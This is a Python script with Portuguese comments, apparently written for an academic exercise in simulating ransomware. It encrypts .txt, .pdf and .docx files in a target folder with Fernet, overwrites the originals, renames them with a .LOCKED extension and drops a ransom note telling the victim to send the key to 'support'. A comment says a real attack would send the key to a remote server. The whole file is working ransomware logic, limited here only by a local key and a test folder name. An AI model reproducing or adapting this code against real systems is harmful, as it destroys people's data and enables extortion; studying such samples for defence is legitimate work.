import os
from cryptography.fernet import Fernet

# Configurações baseadas na sua estrutura
DIRETORIO_ALVO = "test_files"
NOME_CHAVE = "chave_resgate.key"
EXTENSOES_ALVO = (".txt", ".pdf", ".docx")
NOME_NOTA = "LEIA_ME.txt"

def gerar_chave():
    """Gera uma nova chave Fernet e salva no arquivo."""
    # Em um ataque real, essa chave seria enviada para um servidor remoto.
    key = Fernet.generate_key()
    with open(NOME_CHAVE, "wb") as key_file:
        key_file.write(key)
    print(f"[*] Nova chave de criptografia gerada: {NOME_CHAVE}")
    return key

def gerar_nota_resgate():
    """Cria o arquivo de texto com a mensagem de resgate correta."""
    nota_path = os.path.join(DIRETORIO_ALVO, NOME_NOTA)
    
    # O texto que será gravado no arquivo
    conteudo = f"""
    ############################################################
    #             !!! SEUS DADOS FORAM BLOQUEADOS !!!           #
    ############################################################
    
    O QUE ACONTECEU?
    Para sua segurança, todos os seus arquivos foram criptografados.
    Qualquer tentativa de restaurar os arquivos sem a chave correta
    resultará em perda permanente de dados.
    
    COMO RECUPERAR?
    1. Não tente desinstalar este software.
    2. Envie o arquivo '{NOME_CHAVE}' para o suporte.
    3. Após a validação, sua ferramenta de decifração será liberada.
    
    [ESTA É UMA ATIVIDADE ACADÊMICA DA DIO - SEGURANÇA DA INFORMAÇÃO]
    ############################################################
    """
    
    # IMPORTANTE: f.write(conteudo) para gravar o texto, não o caminho.
    with open(nota_path, "w", encoding="utf-8") as f:
        f.write(conteudo)
        
    print(f"[+] Nota de resgate gerada com sucesso em: {nota_path}")
def atacar():
    # Cabeçalho do Ataque
    print("="*50)
    print("SISTEMA DE CRIPTOGRAFIA DE SEGURANÇA (SIMULADO)")
    print("="*50)
    print(f"[*] Verificando diretório: {DIRETORIO_ALVO}...\n")

    # Verifica/Cria a pasta alvo para testes
    if not os.path.exists(DIRETORIO_ALVO):
        os.makedirs(DIRETORIO_ALVO)
        print(f"[-] Pasta {DIRETORIO_ALVO} criada. Coloque arquivos lá para testar.\n")
        return

    # Garante que temos a chave para o ataque
    if not os.path.exists(NOME_CHAVE):
        key = gerar_chave()
    else:
        # Se a chave já existe, reutiliza (para o teste acadêmico)
        with open(NOME_CHAVE, "rb") as k:
            key = k.read()
        print(f"[*] Reutilizando chave existente: {NOME_CHAVE}")
            
    f = Fernet(key)
    arquivos_afetados = 0
    
    # Loop de criptografia
    for arquivo in os.listdir(DIRETORIO_ALVO):
        if arquivo.endswith(EXTENSOES_ALVO) and arquivo != NOME_NOTA:
            caminho_completo = os.path.join(DIRETORIO_ALVO, arquivo)
            
            # Mensagem de alerta ANTES de criptografar
            print(f"[ALERTA] Alvo encontrado: {arquivo}")
            print(f"    -> Aplicando algoritmo AES-256 (Fernet)...")
            
            try:
                # 1. Lê os dados
                with open(caminho_completo, "rb") as file:
                    dados = file.read()
                
                # 2. Criptografa
                dados_cripto = f.encrypt(dados)
                
                # 3. Sobrescreve
                with open(caminho_completo, "wb") as file:
                    file.write(dados_cripto)
                
                # 4. Renomeia e avisa
                os.rename(caminho_completo, caminho_completo + ".LOCKED")
                print(f"    -> Bloqueando acesso: {arquivo}.LOCKED\n")
                arquivos_afetados += 1

            except Exception as e:
                print(f"    [-] ERRO ao criptografar {arquivo}: {e}\n")

    if arquivos_afetados > 0:
        # Cria a nota de resgate
        gerar_nota_resgate()

        # Mensagem final profissional
        print("\n" + "="*50)
        print("STATUS: TODOS OS ARQUIVOS ALVO FORAM SEQUESTRADOS.")
        print(f"TOTAL: {arquivos_afetados} arquivo(s) bloqueado(s).")
        print("CONSULTE A NOTA DE RESGATE PARA INSTRUÇÕES.")
        print("="*50)
    else:
        print("[-] Nenhum arquivo compatível encontrado para criptografar.")

if __name__ == "__main__":
    atacar()
    print("\n[+] Simulação de Ransomware finalizada.")